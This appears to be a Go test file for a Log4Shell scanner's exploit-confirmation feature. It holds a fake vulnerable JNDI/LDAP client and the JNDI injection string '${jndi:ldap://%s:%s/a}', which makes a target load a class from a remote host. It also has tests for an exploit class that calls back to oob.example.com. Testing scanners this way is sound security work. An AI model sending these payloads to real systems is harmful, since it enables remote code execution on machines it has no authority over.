package log4shell

import (
	"bufio"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// --- a fake JNDI-vulnerable client ----------------------------------------
//
// This stands in for a vulnerable JDK: it performs the real LDAP exchange our
// malicious server answers, fetches the referenced class over HTTP, extracts the
// benign callback URL compiled into the class, and performs that callback --
// exactly the observable effect a genuine remote class-load + static-initializer
// run would produce. (A pure-Go test cannot execute JVM bytecode, so the
// "instantiate the class" step is modelled by reading the compiled-in URL from
// the class constant pool and firing it; see rce.go's header for the matching
// honesty note.)

type berElem struct {
	tag     byte
	content []byte
}

func berElems(b []byte) []berElem {
	var out []berElem
	i := 0
	for i < len(b) {
		if i+1 > len(b) {
			break
		}
		tag := b[i]
		i++
		if i >= len(b) {
			break
		}
		l := int(b[i])
		i++
		if l >= 0x80 {
			num := l & 0x7f
			l = 0
			for k := 0; k < num && i < len(b); k++ {
				l = l<<8 | int(b[i])
				i++
			}
		}
		if i+l > len(b) {
			break
		}
		out = append(out, berElem{tag: tag, content: b[i : i+l]})
		i += l
	}
	return out
}

func berReadTLV(br *bufio.Reader) (byte, []byte, error) {
	tag, err := br.ReadByte()
	if err != nil {
		return 0, nil, err
	}
	n, err := readBERLength(br)
	if err != nil {
		return 0, nil, err
	}
	content := make([]byte, n)
	if _, err := io.ReadFull(br, content); err != nil {
		return 0, nil, err
	}
	return tag, content, nil
}

// classCallbackURL scans a class file's constant pool for the http:// Utf8 entry.
func classCallbackURL(class []byte) string {
	if len(class) < 10 {
		return ""
	}
	pos := 8 // magic(4) + minor(2) + major(2)
	cpCount := int(binary.BigEndian.Uint16(class[pos:]))
	pos += 2
	for i := 1; i < cpCount && pos < len(class); i++ {
		tag := class[pos]
		pos++
		switch tag {
		case 1: // Utf8
			l := int(binary.BigEndian.Uint16(class[pos:]))
			pos += 2
			s := string(class[pos : pos+l])
			pos += l
			if strings.HasPrefix(s, "http://") {
				return s
			}
		case 7, 8, 16, 19, 20:
			pos += 2
		case 15:
			pos += 3
		case 3, 4, 9, 10, 11, 12, 17, 18:
			pos += 4
		case 5, 6: // long/double occupy two constant-pool slots
			pos += 8
			i++
		default:
			return ""
		}
	}
	return ""
}

// runFakeJNDIClient performs the full vulnerable-client chain against ldapAuthority.
func runFakeJNDIClient(ldapAuthority string) error {
	conn, err := net.DialTimeout("tcp", ldapAuthority, 3*time.Second)
	if err != nil {
		return fmt.Errorf("dial ldap: %w", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	br := bufio.NewReader(conn)

	// BindRequest (anonymous simple auth).
	bindOp := berTLV(0x60, cat(
		berTLV(0x02, []byte{0x03}), // version 3
		berOctetString(""),         // name
		berTLV(0x80, nil),          // [0] simple auth, empty
	))
	if _, err := conn.Write(berTLV(0x30, cat(berTLV(0x02, []byte{0x01}), bindOp))); err != nil {
		return err
	}
	if _, _, err := berReadTLV(br); err != nil { // BindResponse
		return fmt.Errorf("read bind response: %w", err)
	}

	// SearchRequest (contents are ignored by our server, but well-formed).
	searchOp := berTLV(0x63, cat(
		berOctetString(""),                  // baseObject
		berTLV(0x0a, []byte{0x02}),          // scope wholeSubtree
		berTLV(0x0a, []byte{0x00}),          // derefAliases
		berTLV(0x02, []byte{0x00}),          // sizeLimit
		berTLV(0x02, []byte{0x00}),          // timeLimit
		berTLV(0x01, []byte{0x00}),          // typesOnly
		berTLV(0x87, []byte("objectClass")), // present filter
		berTLV(0x30, nil),                   // attributes
	))
	if _, err := conn.Write(berTLV(0x30, cat(berTLV(0x02, []byte{0x02}), searchOp))); err != nil {
		return err
	}
	tag, msgContent, err := berReadTLV(br)
	if err != nil || tag != 0x30 {
		return fmt.Errorf("read search entry: %w", err)
	}

	// Unwrap LDAPMessage -> SearchResultEntry [APP 4].
	var entry []byte
	for _, e := range berElems(msgContent) {
		if e.tag == 0x64 {
			entry = e.content
		}
	}
	if entry == nil {
		return fmt.Errorf("no SearchResultEntry in response")
	}
	// entry: objectName OCTET, attributes SEQUENCE.
	var attrsSeq []byte
	for _, e := range berElems(entry) {
		if e.tag == 0x30 {
			attrsSeq = e.content
		}
	}
	codebase, className := "", ""
	for _, attr := range berElems(attrsSeq) {
		parts := berElems(attr.content)
		if len(parts) != 2 {
			continue
		}
		name := string(parts[0].content)
		vals := berElems(parts[1].content)
		if len(vals) == 0 {
			continue
		}
		switch name {
		case "javaCodeBase":
			codebase = string(vals[0].content)
		case "javaClassName":
			className = string(vals[0].content)
		}
	}
	if codebase == "" || className == "" {
		return fmt.Errorf("reference missing codebase/className (got %q/%q)", codebase, className)
	}

	// Fetch the referenced class over HTTP.
	resp, err := http.Get(codebase + className + ".class")
	if err != nil {
		return fmt.Errorf("fetch class: %w", err)
	}
	classBytes, _ := io.ReadAll(resp.Body)
	resp.Body.Close()

	// "Instantiate" it: read the compiled-in benign callback URL and fire it.
	cb := classCallbackURL(classBytes)
	if cb == "" {
		return fmt.Errorf("no callback URL found in served class")
	}
	cbResp, err := http.Get(cb)
	if err != nil {
		return fmt.Errorf("benign callback: %w", err)
	}
	cbResp.Body.Close()
	return nil
}

// rceTestConfirmer is an oob.Confirmer that stands up its own HTTP collector,
// hands its address to send as the per-attempt callback host, and reports
// confirmed only if that collector actually receives a request.
type rceTestConfirmer struct{ gotPath string }

func (c *rceTestConfirmer) Confirm(ctx context.Context, send func(host string) error) (bool, string, error) {
	var hit int32
	collector := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		c.gotPath = r.URL.Path
		atomic.StoreInt32(&hit, 1)
	}))
	defer collector.Close()
	host := collector.Listener.Addr().String() // 127.0.0.1:port
	if err := send(host); err != nil {
		return false, "", err
	}
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		if atomic.LoadInt32(&hit) == 1 {
			return true, "test OOB http callback from " + host, nil
		}
		time.Sleep(10 * time.Millisecond)
	}
	return false, "", nil
}

// TestAttemptRCE_BenignCallbackConfirmsExploited exercises the full aggressive
// chain: malicious LDAP referral -> served class -> benign OOB callback observed
// -> Exploited:true.
func TestAttemptRCE_BenignCallbackConfirmsExploited(t *testing.T) {
	agg := &AggressiveConfig{PublicHost: "127.0.0.1", LDAPAddr: "127.0.0.1:0", HTTPAddr: "127.0.0.1:0"}
	confirmer := &rceTestConfirmer{}
	tmpl := "${jndi:ldap://%s:%s/a}"

	// fire models a vulnerable target: on receiving the JNDI payload it runs
	// the fake JNDI client, which fetches our class and performs the callback.
	fire := func(value string) error {
		start := strings.Index(value, "ldap://")
		if start < 0 {
			return fmt.Errorf("no ldap:// in payload %q", value)
		}
		rest := value[start+len("ldap://"):]
		authority := rest
		if slash := strings.IndexByte(rest, '/'); slash >= 0 {
			authority = rest[:slash]
		}
		return runFakeJNDIClient(authority)
	}

	f := attemptRCE(context.Background(), confirmer, agg, "header User-Agent", tmpl, "${jndi:ldap://240.0.0.1:1389/a}", "http://target/", "GET / HTTP/1.1", fire, nil)
	if f == nil {
		t.Fatal("expected an RCE finding when the benign callback is observed, got nil")
	}
	if !f.Exploited || f.Severity != SeverityCritical {
		t.Errorf("expected Exploited=true + Critical, got %+v", *f)
	}
	if !strings.Contains(f.Title, "REMOTE CODE EXECUTION CONFIRMED") {
		t.Errorf("unexpected title %q", f.Title)
	}
	if !strings.Contains(confirmer.gotPath, "l4s") {
		t.Errorf("expected the benign callback to hit the /l4s path, got %q", confirmer.gotPath)
	}
}

// TestAttemptRCE_NoCallbackNoFinding confirms the FP-safety gate: a target that
// does NOT load the class (modern/hardened JDK) produces no callback, so no RCE
// is claimed.
func TestAttemptRCE_NoCallbackNoFinding(t *testing.T) {
	agg := &AggressiveConfig{PublicHost: "127.0.0.1", LDAPAddr: "127.0.0.1:0", HTTPAddr: "127.0.0.1:0"}
	confirmer := &rceTestConfirmer{}
	tmpl := "${jndi:ldap://%s:%s/a}"

	// fire models a hardened target: it never loads the class / never calls back.
	fire := func(value string) error { return nil }

	f := attemptRCE(context.Background(), confirmer, agg, "header User-Agent", tmpl, "${jndi:ldap://240.0.0.1:1389/a}", "http://target/", "GET / HTTP/1.1", fire, nil)
	if f != nil {
		t.Errorf("expected NO finding when the benign callback never arrives, got %+v", *f)
	}
}

// TestAttemptRCE_DisabledIsNoOp confirms nil config / empty PublicHost / nil
// confirmer all short-circuit to no-op.
func TestAttemptRCE_DisabledIsNoOp(t *testing.T) {
	fire := func(value string) error { t.Fatal("fire must not be called when escalation is disabled"); return nil }
	if f := attemptRCE(context.Background(), &rceTestConfirmer{}, nil, "header X", "${jndi:ldap://%s:%s/a}", "p", "u", "r", fire, nil); f != nil {
		t.Errorf("nil AggressiveConfig must be a no-op, got %+v", *f)
	}
	if f := attemptRCE(context.Background(), &rceTestConfirmer{}, &AggressiveConfig{PublicHost: ""}, "header X", "${jndi:ldap://%s:%s/a}", "p", "u", "r", fire, nil); f != nil {
		t.Errorf("empty PublicHost must be a no-op, got %+v", *f)
	}
	if f := attemptRCE(context.Background(), nil, &AggressiveConfig{PublicHost: "127.0.0.1"}, "header X", "${jndi:ldap://%s:%s/a}", "p", "u", "r", fire, nil); f != nil {
		t.Errorf("nil confirmer must be a no-op, got %+v", *f)
	}
}

// TestBuildExploitClass_RoundTrip verifies the served class is structurally
// parseable and carries exactly the per-attempt callback URL.
func TestBuildExploitClass_RoundTrip(t *testing.T) {
	url := "http://abc123.oob.example.com/l4s"
	class := buildExploitClass(url)
	if len(class) < 4 || class[0] != 0xca || class[1] != 0xfe || class[2] != 0xba || class[3] != 0xbe {
		t.Fatalf("missing CAFEBABE magic")
	}
	if got := classCallbackURL(class); got != url {
		t.Errorf("callback URL round-trip = %q, want %q", got, url)
	}
}
